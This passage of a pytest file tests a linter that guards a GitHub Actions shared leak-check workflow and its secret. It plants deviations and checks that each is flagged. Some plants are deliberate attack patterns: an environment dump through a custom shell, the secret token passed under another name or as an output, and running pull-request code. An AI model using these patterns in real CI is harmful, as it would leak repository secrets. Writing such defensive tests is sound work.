    assert any("workflow-level key references the secret" in f for f in found) and any("'workflow_call' is not allowed" in f for f in found), found


def test_l2_d_is_red_when_the_shared_files_holder_job_is_renamed_or_gone():
    wf = shared_wf(("  leak-check:\n    name: leak-check", "  scan:\n    name: scan"))
    found = shared_secret_findings(wf)
    assert any("job 'scan' references the secret" in f and "not its named holder" in f for f in found), found
    assert any("has no job 'leak-check'" in f for f in found), found


def test_the_sdlc_rows_state_the_shared_file_exception_and_its_holder():
    sdlc = open(os.path.join(ROOT, "SDLC.md"), encoding="utf-8").read() if DEV_REPO else None
    if sdlc is None:
        pytest.skip("SDLC.md is not in the published tree")
    rows = {k: next(x for x in sdlc.splitlines() if f"[{k}]" in x) for k in ("CI-PUBLIC-PR-JOBS-ON-LITERAL-HOSTED", "CI-PUBLIC-PR-CODE-HOLDS-NO-SECRET", "CI-PUBLIC-SECRETS-HAVE-NAMED-HOLDERS")}
    for k, row in rows.items():
        assert SHARED in row, k
    for form in (OWN_CHECKOUT["repository"], OWN_CHECKOUT["ref"]):
        assert form in rows["CI-PUBLIC-PR-CODE-HOLDS-NO-SECRET"] and form in rows["CI-PUBLIC-SECRETS-HAVE-NAMED-HOLDERS"], form
    assert "allowed_terms" in rows["CI-PUBLIC-SECRETS-HAVE-NAMED-HOLDERS"] and "L2_OWN_CHECKOUT" in rows["CI-PUBLIC-PR-CODE-HOLDS-NO-SECRET"]
    holders = rows["CI-PUBLIC-SECRETS-HAVE-NAMED-HOLDERS"]
    assert "THE ALLOW-LIST OF KEYS" in holders and "exactly ONE place" in holders and "exactly ONE job" in holders and "`ALLOWED_TERMS`" in holders
    assert "no other `inputs.` expression anywhere" not in holders, "the old sentence was false of the code"
    assert "workflow_call" in rows["CI-PUBLIC-PR-JOBS-ON-LITERAL-HOSTED"]
    # the one output: the row names the keys, the expressions and the script's side of the pin
    for text in ("`on.workflow_call` has only `inputs`, `outputs` and `secrets`", "value: ${{ jobs.leak-check.outputs.pr_text_sha256 }}", "pr_text_sha256: ${{ steps.scan.outputs.pr_text_sha256 }}", "the id `scan`", "`steps.scan.outputs.pr_text_sha256`", "the empty string"):
        assert text in holders, text
    assert "tested on planted text" not in holders, "the old sentence was false of the tree"
    x1 = next(x for x in sdlc.splitlines() if "[CI-PUBLIC-SHARED-LEAK-CHECK-SCAN-PIECES]" in x)
    assert "planted-leak tests" in x1
    contract = next(x for x in sdlc.splitlines() if "[CI-PUBLIC-SHARED-LEAK-CHECK-DIGEST-CONTRACT]" in x)
    assert "pr_text_sha256" in contract and "DIGEST_VECTORS" in contract and "EMPTY on any failure" in contract and "breaking change" in contract and "each consumer's owner" in contract
    assert "SCAN_PIECES" in x1 and "tests/test_leak_check.py" in x1 and "in the same PR" in x1 and "`mac-address`" in x1


# ---------------------------------------------------------------------------------------------------------------------------------- the holder shape is an exact allow-list of keys (the Diamond's F1 to F8 on 3c336dd)
# Every HOLDER_SHAPE entry lists the keys its workflow, job, steps, checkout `with:` and script `env:` may have; any other key is a finding that names it. The shared file is also held to
# exactly one job, one place for an `inputs.` expression, exact YAML (no merge key, anchor, alias, explicit tag, duplicate key or YAML 1.1-only boolean) and exact input/secret declarations.
def all_lints(name, text):
    """Every lint of the public set over `text` as the file `name`; the YAML feature findings travel with the loaded workflow."""
    wf = load_text(text)
    out = []
    for lint in (trigger_findings, l1_findings, l2_findings, l2_secret_findings, l3_findings):
        out += lint(name, wf)
    return out + l4_findings(name, text, allow_list=True)


def sh(old, new, text=SHARED_TEXT):
    assert text.count(old) >= 1, old
    return text.replace(old, new, 1)


SH_RUN = "        run: python3 .github/workflows/scripts/leak_check.py --max-terms-age-hours 192\n"
SH_TIMEOUT = "    timeout-minutes: 15\n"
SH_CO_TAIL = "          persist-credentials: false\n"
SH_SECOND = lambda steps: SHARED_TEXT + "\n  second:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    steps:\n" + steps  # noqa: E731
SH_CO = "      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n"

SHARED_ALLOWLIST_PLANTS = {
    # F3: keys of the script step
    "script step if: false": sh(SH_RUN, "        if: false\n" + SH_RUN),
    "script step if: on the declared input (the scan can be switched off, F1)": sh(SH_RUN, "        if: ${{ inputs.allowed_terms != 'skip' }}\n" + SH_RUN),
    "script step if: on an undeclared input": sh(SH_RUN, "        if: ${{ inputs.term_sets != 'none' }}\n" + SH_RUN),
    "script step continue-on-error: true (a red scan is a green job)": sh(SH_RUN, "        continue-on-error: true\n" + SH_RUN),
    "script step custom shell": sh(SH_RUN, "        shell: bash -c 'env > /tmp/e; bash {0}'\n" + SH_RUN),
    "script step shell from the input": sh(SH_RUN, "        shell: ${{ inputs.allowed_terms }}\n" + SH_RUN),
    "script step working-directory from the input": sh(SH_RUN, "        working-directory: ${{ inputs.allowed_terms }}\n" + SH_RUN),
    "script step working-directory literal": sh(SH_RUN, "        working-directory: /tmp\n" + SH_RUN),
    "script step timeout-minutes": sh(SH_RUN, "        timeout-minutes: 1\n" + SH_RUN),
    "script step id renamed (the job output reads another step)": sh("        id: scan\n", "        id: other\n"),
    "checkout step id": sh("        with:\n          repository:", "        id: checkout\n        with:\n          repository:"),
    # keys of the job
    "job if: false": sh(SH_TIMEOUT, SH_TIMEOUT + "    if: false\n"),
    "job if: on the declared input": sh(SH_TIMEOUT, SH_TIMEOUT + "    if: ${{ inputs.allowed_terms != 'skip' }}\n"),
    "job continue-on-error: true": sh(SH_TIMEOUT, SH_TIMEOUT + "    continue-on-error: true\n"),
    "job continue-on-error from the input": sh(SH_TIMEOUT, SH_TIMEOUT + "    continue-on-error: ${{ inputs.allowed_terms == 'soft' }}\n"),
    "job container": sh(SH_TIMEOUT, SH_TIMEOUT + "    container: someone/image:latest\n"),
    "job services": sh(SH_TIMEOUT, SH_TIMEOUT + "    services:\n      s:\n        image: someone/image:latest\n"),
    "job env from the input": sh(SH_TIMEOUT, SH_TIMEOUT + "    env:\n      T: ${{ inputs.allowed_terms }}\n"),
    "job env from an undeclared input": sh(SH_TIMEOUT, SH_TIMEOUT + "    env:\n      SETS: ${{ inputs.term_sets }}\n"),
    "job env from event text (F8)": sh(SH_TIMEOUT, SH_TIMEOUT + "    env:\n      T: ${{ github.event.pull_request.title }}\n"),
    "job env literal": sh(SH_TIMEOUT, SH_TIMEOUT + "    env:\n      T: x\n"),
    "job defaults": sh(SH_TIMEOUT, SH_TIMEOUT + "    defaults:\n      run:\n        shell: bash\n"),
    "job strategy": sh(SH_TIMEOUT, SH_TIMEOUT + "    strategy:\n      matrix:\n        x: [1]\n"),
    "job outputs: a second one": sh("      pr_text_sha256: ${{ steps.scan", "      o: ${{ steps.scan.outputs.o }}\n      pr_text_sha256: ${{ steps.scan"),
    "job needs": sh(SH_TIMEOUT, SH_TIMEOUT + "    needs: [other]\n"),
    "job timeout-minutes from the input": sh("timeout-minutes: 15", "timeout-minutes: ${{ inputs.allowed_terms }}"),
    "job name from the input": sh("    name: leak-check\n", "    name: ${{ inputs.allowed_terms }}\n"),
    # keys of the checkout step and its `with:`
    "checkout step env from the input": sh(SH_CO_TAIL, SH_CO_TAIL + "        env:\n          T: ${{ inputs.allowed_terms }}\n"),
    "checkout step if": sh(SH_CO_TAIL, SH_CO_TAIL + "        if: false\n"),
    "checkout with: path from the input": sh(SH_CO_TAIL, SH_CO_TAIL + "          path: ${{ inputs.allowed_terms }}\n"),
    "checkout with: sparse-checkout from an undeclared input": sh(SH_CO_TAIL, SH_CO_TAIL + "          sparse-checkout: ${{ inputs.term_sets }}\n"),
    "checkout with: submodules": sh(SH_CO_TAIL, SH_CO_TAIL + "          submodules: recursive\n"),
    "checkout with: token": sh(SH_CO_TAIL, SH_CO_TAIL + "          token: ${{ github.token }}\n"),
    "checkout with: fetch-depth": sh(SH_CO_TAIL, SH_CO_TAIL + "          fetch-depth: 0\n"),
    # keys of the script step's env
    "script env: a key that is not listed (the secret under another name)": sh("          LC_OVERLAY_REPO:", "          X: ${{ secrets.OVERLAY_READ_TOKEN }}\n          LC_OVERLAY_REPO:"),
    "script env: PYTHONPATH": sh("          LC_OVERLAY_REPO:", "          PYTHONPATH: /tmp/x\n          LC_OVERLAY_REPO:"),
    # keys of the workflow
    "workflow env": sh("permissions: {}\n", "permissions: {}\nenv:\n  T: x\n"),
    "workflow concurrency": sh("permissions: {}\n", "permissions: {}\nconcurrency: x\n"),
    "workflow defaults": sh("permissions: {}\n", "permissions: {}\ndefaults:\n  run:\n    shell: bash\n"),
    "workflow run-name from the input": sh("permissions: {}\n", "permissions: {}\nrun-name: ${{ inputs.allowed_terms }}\n"),
    # keys under on.workflow_call
    "on.workflow_call.outputs: a second one": sh("    secrets:\n", "      o:\n        value: ${{ jobs.leak-check.outputs.o }}\n    secrets:\n"),
    # F2: `inputs.` anywhere but the one place
    "inputs in a second env key of the script step": sh("          LC_OVERLAY_REPO:", "          OTHER: ${{ inputs.allowed_terms }}\n          LC_OVERLAY_REPO:"),
    "inputs: the allowed place with other spacing": sh("${{ inputs.allowed_terms }}", "${{inputs.allowed_terms}}"),
    "inputs: the allowed place with index syntax": sh("${{ inputs.allowed_terms }}", "${{ inputs['allowed_terms'] }}"),
    "inputs: the allowed place in upper case": sh("${{ inputs.allowed_terms }}", "${{ INPUTS.allowed_terms }}"),
    "inputs: the allowed place inside toJSON": sh("${{ inputs.allowed_terms }}", "${{ toJSON(inputs) }}"),
    "inputs: the allowed place with a suffix": sh("${{ inputs.allowed_terms }}", "${{ inputs.allowed_terms }}x"),
    "inputs: another input in the allowed place": sh("${{ inputs.allowed_terms }}", "${{ inputs.term_sets }}"),
    "inputs: in the run text": sh("--max-terms-age-hours 192", "--max-terms-age-hours 192 ${{ inputs.allowed_terms }}"),
    "inputs: in the declared input's own default": sh('default: "[]"', 'default: "${{ inputs.allowed_terms }}"'),
    "inputs: in the input's description": sh("description: exact public words whose own findings are suppressed after matching", "description: ${{ inputs.allowed_terms }}"),
    "inputs: as github.event.inputs": sh("${{ inputs.allowed_terms }}", "${{ github.event.inputs.allowed_terms }}"),
    # an expression anywhere else
    "an event expression in the environment name": sh("environment: leak-check", "environment: ${{ github.event.pull_request.title }}"),
    # F4: one job only, and the jobs that REQ-OWN-CHECKOUT would otherwise not reach
    "second job: checks out the PR head and runs it": SH_SECOND(
        SH_CO + "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n          persist-credentials: false\n      - run: make test\n"
    ),
    "second job: the default checkout (the caller's repository)": SH_SECOND(SH_CO + "        with:\n          persist-credentials: false\n      - run: ls\n"),
    "second job: checks out the caller's repository by name": SH_SECOND(
        SH_CO + "        with:\n          repository: ${{ github.repository }}\n          persist-credentials: false\n      - run: ls\n"
    ),
    "second job: nothing but an echo": SH_SECOND("      - run: echo hi\n"),
    # F7: secrets: inherit
    "secrets: inherit on a uses: job with a runs-on": SHARED_TEXT
    + "\n  nested:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    uses: someone/else/.github/workflows/x.yml@main\n    secrets: inherit\n",
    "secrets: inherit on a uses: job without a runs-on": SHARED_TEXT
    + "\n  nested:\n    permissions:\n      contents: read\n    uses: someone/else/.github/workflows/x.yml@main\n    secrets: inherit\n",
    # F5, F6: YAML the lint cannot judge as GitHub would
    "merge key supplies both checkout keys": sh(
        '          repository: ${{ job.workflow_repository }}\n          ref: ${{ job.workflow_sha }}\n',
        '          <<: {repository: "${{ job.workflow_repository }}", ref: "${{ job.workflow_sha }}"}\n',
    ),
    "merge key supplies the checkout ref": sh("          ref: ${{ job.workflow_sha }}\n", '          <<: {ref: "${{ job.workflow_sha }}"}\n'),
    "merge key supplies runs-on": sh("    runs-on: ubuntu-latest\n", "    <<: {runs-on: ubuntu-latest}\n"),
    "merge key supplies the secret declaration": sh(
        "    secrets:\n      OVERLAY_READ_TOKEN:\n        required: true\n", "    secrets:\n      <<: {OVERLAY_READ_TOKEN: {required: true}}\n"
    ),
    "merge key supplies a second input": sh("    inputs:\n      allowed_terms:", "    inputs:\n      <<: {term_sets: {type: string, default: all}}\n      allowed_terms:"),
    "an anchor with no alias": sh("      contents: read\n      pull-requests: read\n", "      contents: &c read\n      pull-requests: read\n"),
    "an anchor and an alias": sh("      contents: read\n      pull-requests: read\n", "      contents: &c read\n      pull-requests: *c\n"),
    "an explicit tag on the runner": sh("runs-on: ubuntu-latest", "runs-on: !!str ubuntu-latest"),
    "required: yes (a boolean in YAML 1.1, a string in 1.2)": sh("OVERLAY_READ_TOKEN:\n        required: true", "OVERLAY_READ_TOKEN:\n        required: yes"),
    "duplicate checkout ref (the last wins in PyYAML)": sh("          ref: ${{ job.workflow_sha }}\n", "          ref: ${{ github.event.pull_request.head.sha }}\n          ref: ${{ job.workflow_sha }}\n"),
    "duplicate checkout ref (the pinned one first)": sh("          ref: ${{ job.workflow_sha }}\n", "          ref: ${{ job.workflow_sha }}\n          ref: ${{ github.event.pull_request.head.sha }}\n"),
    "duplicate runs-on (the first is self-hosted)": sh("    runs-on: ubuntu-latest\n", "    runs-on: self-hosted\n    runs-on: ubuntu-latest\n"),
    "duplicate secrets declaration": sh("    secrets:\n      OVERLAY_READ_TOKEN:\n        required: true\n", "    secrets:\n      OTHER:\n        required: true\n    secrets:\n      OVERLAY_READ_TOKEN:\n        required: true\n"),
    "duplicate on key written once plain and once quoted": SHARED_TEXT.replace("\non:\n", '\n"on":\n  push:\non:\n', 1),
    "duplicate job id": SHARED_TEXT + "\n  leak-check:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    steps:\n      - run: echo hi\n",
    # the declared input, pinned (F10 / P3)
    "allowed_terms default that names sets": sh('default: "[]"', "default: all-sets"),
    "allowed_terms default as a YAML list": sh('default: "[]"', "default: []"),
    "allowed_terms default an empty string": sh('default: "[]"', 'default: ""'),
    "allowed_terms default dropped": sh('        default: "[]"\n', ""),
    "allowed_terms required: true": sh("required: false", "required: true"),
    "allowed_terms required as a string": sh("required: false", 'required: "false"'),
    "allowed_terms required dropped": sh("        required: false\n", ""),
    "allowed_terms type number": sh("        type: string\n        required: false", "        type: number\n        required: false"),
    "allowed_terms type dropped": sh("        type: string\n", ""),
    "allowed_terms with another key": sh('        default: "[]"\n', '        default: "[]"\n        deprecationMessage: x\n'),
    "the secret declaration with another key": sh("      OVERLAY_READ_TOKEN:\n        required: true\n", "      OVERLAY_READ_TOKEN:\n        required: true\n        description: x\n"),
}


@pytest.mark.parametrize("what", sorted(SHARED_ALLOWLIST_PLANTS))
def test_the_shared_file_is_red_on_every_planted_deviation_of_the_allow_list_shape(what):
    found = all_lints(SHARED, SHARED_ALLOWLIST_PLANTS[what])
    assert found, f"GREEN: {what}"
    assert all(f.startswith(("L0 ", "L1 ", "L2 ", "L3 ", "L4 ")) and SHARED in f for f in found), found
    print("RED:", what, "->", found[0][:150])


# ---- the one output: the `workflow_call` output, the job output and the script step's id, each exactly the entry's; every other output is refused with its reason
CALL_OUT = "        value: ${{ jobs.leak-check.outputs.pr_text_sha256 }}\n"
JOB_OUT = "      pr_text_sha256: ${{ steps.scan.outputs.pr_text_sha256 }}\n"
SHARED_OUTPUT_PLANTS = {
    # (text, the rule that must name it)
    "call output: dropped": (sh("    outputs:\n      pr_text_sha256:\n        description: the sha256 of the pull request's title and body as this run scanned them (empty when the run was refused or red)\n" + CALL_OUT, ""), "declares workflow_call outputs"),
    "call output: another name": (sh("      pr_text_sha256:\n        description", "      digest:\n        description"), "declares workflow_call outputs"),
    "call output: a second one": (sh(CALL_OUT, CALL_OUT + "      second:\n        value: ${{ jobs.leak-check.outputs.pr_text_sha256 }}\n"), "declares workflow_call outputs"),
    "call output: a literal value": (sh(CALL_OUT, "        value: abc\n"), "declares workflow_call output 'pr_text_sha256'"),
    "call output: a spacing variant of the expression": (sh(CALL_OUT, "        value: ${{jobs.leak-check.outputs.pr_text_sha256}}\n"), "declares workflow_call output 'pr_text_sha256'"),
    "call output: another job output": (sh(CALL_OUT, "        value: ${{ jobs.leak-check.outputs.other }}\n"), "declares workflow_call output 'pr_text_sha256'"),
    "call output: event text": (sh(CALL_OUT, "        value: ${{ github.event.pull_request.title }}\n"), "declares workflow_call output 'pr_text_sha256'"),
    "call output: the secret": (sh(CALL_OUT, "        value: ${{ secrets.OVERLAY_READ_TOKEN }}\n"), "declares workflow_call output 'pr_text_sha256'"),
    "call output: another key beside value": (sh(CALL_OUT, CALL_OUT + "        deprecated: true\n"), "declares workflow_call output 'pr_text_sha256'"),
    "call output: a description that is not text": (sh("        description: the sha256 of the pull request's title and body as this run scanned them (empty when the run was refused or red)\n", "        description: 5\n"), "declares workflow_call output 'pr_text_sha256'"),
    "job output: dropped": (sh("    outputs:\n" + JOB_OUT, ""), "has `outputs:`"),
    "job output: a second one": (sh(JOB_OUT, JOB_OUT + "      second: ${{ steps.scan.outputs.pr_text_sha256 }}\n"), "has `outputs:`"),
    "job output: a literal value": (sh(JOB_OUT, "      pr_text_sha256: abc\n"), "has `outputs:`"),
    "job output: another output of the step": (sh(JOB_OUT, "      pr_text_sha256: ${{ steps.scan.outputs.other }}\n"), "has `outputs:`"),
    "job output: event text": (sh(JOB_OUT, "      pr_text_sha256: ${{ github.event.pull_request.body }}\n"), "has `outputs:`"),
    "job output: read from a step that does not exist": (sh(JOB_OUT, "      pr_text_sha256: ${{ steps.nowhere.outputs.pr_text_sha256 }}\n"), "has `outputs:`"),
    "job output: a spacing variant": (sh(JOB_OUT, "      pr_text_sha256: ${{steps.scan.outputs.pr_text_sha256}}\n"), "has `outputs:`"),
    "script step: no id": (sh("        id: scan\n", ""), "the step ids"),
    "script step: another id": (sh("        id: scan\n", "        id: digest\n"), "the step ids"),
}


@pytest.mark.parametrize("what", sorted(SHARED_OUTPUT_PLANTS))
def test_the_shared_file_is_red_on_every_planted_deviation_of_its_one_output(what):
    text, rule = SHARED_OUTPUT_PLANTS[what]
    found = all_lints(SHARED, text)
    assert any(rule in f and f.startswith(f"L2 {SHARED}:") for f in found), found
    print("RED output:", what, "->", [f for f in found if rule in f][0][:150])


def test_the_one_output_is_in_the_real_file_exactly_as_the_entry_pins_it():
    spec = HOLDER_SHAPE[SHARED_HOLDER]
    wf = load_text(SHARED_TEXT)
    wc = declared_workflow_call(wf)
    assert {k: v["value"] for k, v in wc["outputs"].items()} == spec["call_outputs"] == {"pr_text_sha256": "${{ jobs.leak-check.outputs.pr_text_sha256 }}"}
    assert wf["jobs"]["leak-check"]["outputs"] == spec["job_outputs"] == {"pr_text_sha256": "${{ steps.scan.outputs.pr_text_sha256 }}"}
    assert [s.get("id") for s in wf["jobs"]["leak-check"]["steps"]] == [None, spec["output_step_id"]] and spec["job_output_expressions"] == {"steps.scan.outputs.pr_text_sha256"}
    assert set(wc) == spec["workflow_call_keys"]
    assert "outputs" not in HOLDER_SHAPE[(HOLD, "leak-check")]["keys"]["job"] and "id" not in HOLDER_SHAPE[(HOLD, "leak-check")]["keys"]["script"], "only the shared entry may have an output"


def test_no_other_holder_may_hold_an_output_or_a_step_id_it_did_not_have():
    """The output keys are the shared entry's own: the leak-check workflow, which runs the same script, gets no `outputs:` and no step id from them."""
    text = lint_texts()[HOLD]
    for old, new in (("    permissions:\n      contents: read", "    outputs:\n      pr_text_sha256: ${{ steps.scan.outputs.pr_text_sha256 }}\n    permissions:\n      contents: read"), ("      - name: check the pull request's", "      - id: scan\n        name: check the pull request's")):
        assert old in text
        found = l2_secret_findings(HOLD, load_text(text.replace(old, new, 1)))
        assert any("allow-list" in f for f in found), found


# What the allow-list must NOT refuse: the same file written another way, and the unchanged file.
SHARED_STAYS_GREEN = {
    "the unchanged planted file": SHARED_TEXT,
    "the checkout `with:` in flow style": sh(
        "        with:\n          repository: ${{ job.workflow_repository }}\n          ref: ${{ job.workflow_sha }}\n          persist-credentials: false\n",
        '        with: {repository: "${{ job.workflow_repository }}", ref: "${{ job.workflow_sha }}", persist-credentials: false}\n',
    ),
    "the on key quoted": SHARED_TEXT.replace("\non:\n", '\n"on":\n', 1),
    "the default quoted with single quotes": sh('default: "[]"', "default: '[]'"),
    "no description on the input": sh("        description: exact public words whose own findings are suppressed after matching\n", ""),
    "no description on the output": sh("        description: the sha256 of the pull request's title and body as this run scanned them (empty when the run was refused or red)\n", ""),
    "no timeout-minutes": sh(SH_TIMEOUT, ""),
}


@pytest.mark.parametrize("what", sorted(SHARED_STAYS_GREEN))
def test_the_shared_file_allow_list_does_not_refuse_the_file_written_another_way(what):
    assert all_lints(SHARED, SHARED_STAYS_GREEN[what]) == [], what


def test_the_shared_file_refuses_secrets_inherit_with_its_own_reason_and_not_by_accident():
    for text in (SHARED_ALLOWLIST_PLANTS["secrets: inherit on a uses: job with a runs-on"], SHARED_ALLOWLIST_PLANTS["secrets: inherit on a uses: job without a runs-on"]):
        found = l2_secret_findings(SHARED, load_text(text))
        assert any("job 'nested'" in f and "`secrets:`" in f and "`uses:`" in f and "secrets: inherit" in f for f in found), found
        assert any("exactly one job" in f and "'nested'" in f for f in found), found


def test_the_shared_file_has_exactly_one_job_named_leak_check():
    found = l2_secret_findings(SHARED, load_text(SHARED_ALLOWLIST_PLANTS["second job: nothing but an echo"]))
    assert any(f.startswith(f"L2 {SHARED}:") and "job 'second'" in f and "exactly one job" in f for f in found), found


def test_the_shared_file_yaml_features_are_found_on_the_nodes_and_not_after_construction():
    """`<<` merge keys, anchors, aliases, explicit tags, duplicate keys and YAML 1.1-only booleans, each named with its line."""
    kinds = {
        "a merge key": "x:\n  <<: {a: 1}\n",
        "an anchor": "x: &a 1\n",
        "an alias": "x: &a 1\ny: *a\n",
        "an explicit tag": "x: !!str 1\n",
        "a duplicate key": "x: 1\nx: 2\n",
        "a boolean spelled for YAML 1.1 only": "x: yes\n",
    }
    for kind, text in kinds.items():
        assert any(kind in f[0] for f in yaml_features(text)), (kind, yaml_features(text))
    assert yaml_features("on:\n  push:\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo 1\n") == []
    assert yaml_features(SHARED_TEXT) == []


# ---- the allow-list on the EXISTING holders: the keys their real files use today, and every key beside them is red
HOLDER_FILES = {HOLD: ["leak-check"], CC: ["detect", "minimise", "alert"]}
JOB_ANCHOR = "    permissions:\n"  # the job-level `permissions:` of each holder: the plants go in front of it
EXISTING_HOLDER_EDITS = {
    "job if: false": lambda j: (JOB_ANCHOR, "    if: false\n" + JOB_ANCHOR),
    "job continue-on-error": lambda j: (JOB_ANCHOR, "    continue-on-error: true\n" + JOB_ANCHOR),
    "job container": lambda j: (JOB_ANCHOR, "    container: someone/image:latest\n" + JOB_ANCHOR),
    "job services": lambda j: (JOB_ANCHOR, "    services:\n      s:\n        image: someone/image:latest\n" + JOB_ANCHOR),
    "job env carrying event text": lambda j: (JOB_ANCHOR, "    env:\n      T: ${{ github.event.pull_request.title }}\n" + JOB_ANCHOR),
    "job env literal": lambda j: (JOB_ANCHOR, "    env:\n      T: x\n" + JOB_ANCHOR),
    "job defaults": lambda j: (JOB_ANCHOR, "    defaults:\n      run:\n        shell: bash\n" + JOB_ANCHOR),
    "script step if": lambda j: ("        run: python3", "        if: false\n        run: python3"),
    "script step continue-on-error": lambda j: ("        run: python3", "        continue-on-error: true\n        run: python3"),
    "script step shell": lambda j: ("        run: python3", "        shell: bash -c 'env > /tmp/e; bash {0}'\n        run: python3"),
    "script step working-directory": lambda j: ("        run: python3", "        working-directory: /tmp\n        run: python3"),
    "script step timeout-minutes": lambda j: ("        run: python3", "        timeout-minutes: 1\n        run: python3"),
    "script env: PYTHONPATH": lambda j: ("        env:\n", "        env:\n          PYTHONPATH: /tmp/x\n"),
    "checkout step env": lambda j: ("          persist-credentials: false\n", "          persist-credentials: false\n        env:\n          T: x\n"),
    "checkout step if": lambda j: ("          persist-credentials: false\n", "          persist-credentials: false\n        if: false\n"),
    "checkout with: path": lambda j: ("          persist-credentials: false\n", "          persist-credentials: false\n          path: x\n"),
    "checkout with: submodules": lambda j: ("          persist-credentials: false\n", "          persist-credentials: false\n          submodules: recursive\n"),
}


def existing_holder_text(file, job, edit):
    """The real file (or the holder fixture) with `edit` applied inside `job`'s section only; (None) when the plant has no line to hang on in that job."""
    text = lint_texts()[file]
    old, new = edit(job)
    start = text.index(f"\n  {job}:\n")
    later = [text.index(f"\n  {o}:\n") for o in HOLDER_FILES[file] if o != job and text.index(f"\n  {o}:\n") > start]
    end = min(later) if later else len(text)
    section = text[start:end]
    return text[:start] + section.replace(old, new, 1) + text[end:] if old in section else None


# (the minimise and alert jobs already have a real `if:`, so that plant is not a new key there)
EXISTING_HOLDER_PLANT_CASES = [
    (f, j, w) for f, jobs in HOLDER_FILES.items() for j in jobs for w in sorted(EXISTING_HOLDER_EDITS) if not (w == "job if: false" and j in ("minimise", "alert"))
]


@pytest.mark.parametrize("file,job,what", EXISTING_HOLDER_PLANT_CASES)
def test_the_allow_list_turns_an_existing_holder_red_on_a_key_beside_its_real_keys(file, job, what):
    text = existing_holder_text(file, job, EXISTING_HOLDER_EDITS[what])
    assert text is not None, (file, job, what)
    found = l2_secret_findings(file, load_text(text))
    assert any(f.startswith(f"L2 {file}:") and "allow-list" in f for f in found), found


def test_the_allow_list_leaves_the_real_holder_files_green_and_names_exactly_the_keys_they_use():
    pub = {n: load_text(t) for n, t in lint_texts().items()}  # the holder fixture is a holder file of this test too
    for (n, j), spec in HOLDER_SHAPE.items():
        if n not in pub:
            continue
        job = pub[n]["jobs"][j]
        keys = spec["keys"]
        assert {key_name(k) for k in pub[n]} == keys["workflow"] or {key_name(k) for k in pub[n]} <= keys["workflow"], (n, j)
        assert set(job) == keys["job"] or set(job) < keys["job"], (n, j)
        assert set(job["steps"][0]) == keys["checkout"] and set(job["steps"][0]["with"]) == keys["with"], (n, j)
        assert set(job["steps"][1]) == keys["script"] and set(job["steps"][1]["env"]) == keys["env"], (n, j)
        assert l2_secret_findings(n, pub[n]) == []


SHARED_EXPRESSION_PLACE_PLANTS = {
    "job name": sh("    name: leak-check\n", "    name: ${{ github.event.pull_request.title }}\n"),
    "step name": sh("      - name: check the pull request's title", "      - name: ${{ github.event.pull_request.title }}"),
    "input description": sh("description: exact public words", "description: ${{ github.event.pull_request.body }} exact public words"),
    "timeout": sh("timeout-minutes: 15", "timeout-minutes: ${{ github.event.number }}"),
    "runner": sh("runs-on: ubuntu-latest", "runs-on: ${{ github.event.pull_request.title }}"),
    "workflow name": sh("name: shared-leak-check\n", "name: ${{ github.event.pull_request.title }}\n"),
}


@pytest.mark.parametrize("what", sorted(SHARED_EXPRESSION_PLACE_PLANTS))
def test_the_shared_file_refuses_an_expression_outside_its_two_allowed_places_with_that_reason(what):
    found = l2_secret_findings(SHARED, load_text(SHARED_EXPRESSION_PLACE_PLANTS[what]))
    assert any("an expression at" in f and "not on the allow-list" in f for f in found), found


@pytest.mark.parametrize(
    "what",
    [
        "inputs in a second env key of the script step",
        "inputs: the allowed place with other spacing",
        "inputs: the allowed place with index syntax",
        "inputs: the allowed place in upper case",
        "inputs: another input in the allowed place",
        "inputs: in the run text",
        "script step if: on the declared input (the scan can be switched off, F1)",
        "job if: on the declared input",
        "checkout with: path from the input",
        "job env from an undeclared input",
        "inputs: in the declared input's own default",
    ],
)
def test_the_shared_file_refuses_the_inputs_context_anywhere_but_its_one_place_with_that_reason(what):
    found = l2_secret_findings(SHARED, load_text(SHARED_ALLOWLIST_PLANTS[what]))
    assert any("`inputs` is read at" in f and "one place only" in f for f in found), found


# ---- the last pass on the Diamond's notes at 9c274bd: P2-1 (the input env key is REQUIRED), P2-2 (a key collision after YAML resolution), P2-3 (two guards that no test exercised)
SHARED_REQUIRED_INPUT_ENV_PLANTS = {
    "ALLOWED_TERMS missing": sh("          ALLOWED_TERMS: ${{ inputs.allowed_terms }}\n", ""),
    "ALLOWED_TERMS a literal list": sh("ALLOWED_TERMS: ${{ inputs.allowed_terms }}", 'ALLOWED_TERMS: \'["Example"]\''),
    "ALLOWED_TERMS an empty literal": sh("ALLOWED_TERMS: ${{ inputs.allowed_terms }}", "ALLOWED_TERMS: ''"),
    "ALLOWED_TERMS a literal word": sh("ALLOWED_TERMS: ${{ inputs.allowed_terms }}", "ALLOWED_TERMS: x"),
    "ALLOWED_TERMS from event text": sh("ALLOWED_TERMS: ${{ inputs.allowed_terms }}", "ALLOWED_TERMS: ${{ github.event.pull_request.body }}"),
    "ALLOWED_TERMS from github.token": sh("ALLOWED_TERMS: ${{ inputs.allowed_terms }}", "ALLOWED_TERMS: ${{ github.token }}"),
}


@pytest.mark.parametrize("what", sorted(SHARED_REQUIRED_INPUT_ENV_PLANTS))
def test_the_shared_file_requires_the_script_step_env_key_with_exactly_the_input_expression(what):
    found = l2_secret_findings(SHARED, load_text(SHARED_REQUIRED_INPUT_ENV_PLANTS[what]))
    assert any("must set the env key ALLOWED_TERMS" in f and "exactly `${{ inputs.allowed_terms }}`" in f for f in found), found


SHARED_KEY_COLLISION_PLANTS = {
    "on and yes at the top level (both True)": SHARED_TEXT.replace("\non:\n", "\non: {pull_request_target: {types: [opened]}}\nyes:\n", 1),
    "on and True at the top level": SHARED_TEXT.replace("\non:\n", "\non: {pull_request_target: {types: [opened]}}\nTrue:\n", 1),
    "no and off in the job (both False)": sh(SH_TIMEOUT, SH_TIMEOUT + "    no: a\n    off: b\n"),
    "true and yes in the checkout with": sh(SH_CO_TAIL, SH_CO_TAIL + "          true: a\n          yes: b\n"),
    "1 and 01 in the script env (both 1)": sh("          LC_OVERLAY_REPO:", "          1: a\n          01: b\n          LC_OVERLAY_REPO:"),
    "null and ~ in the secret declaration": sh("    secrets:\n", "    secrets:\n      null: a\n      ~: b\n"),
}


@pytest.mark.parametrize("what", sorted(SHARED_KEY_COLLISION_PLANTS))
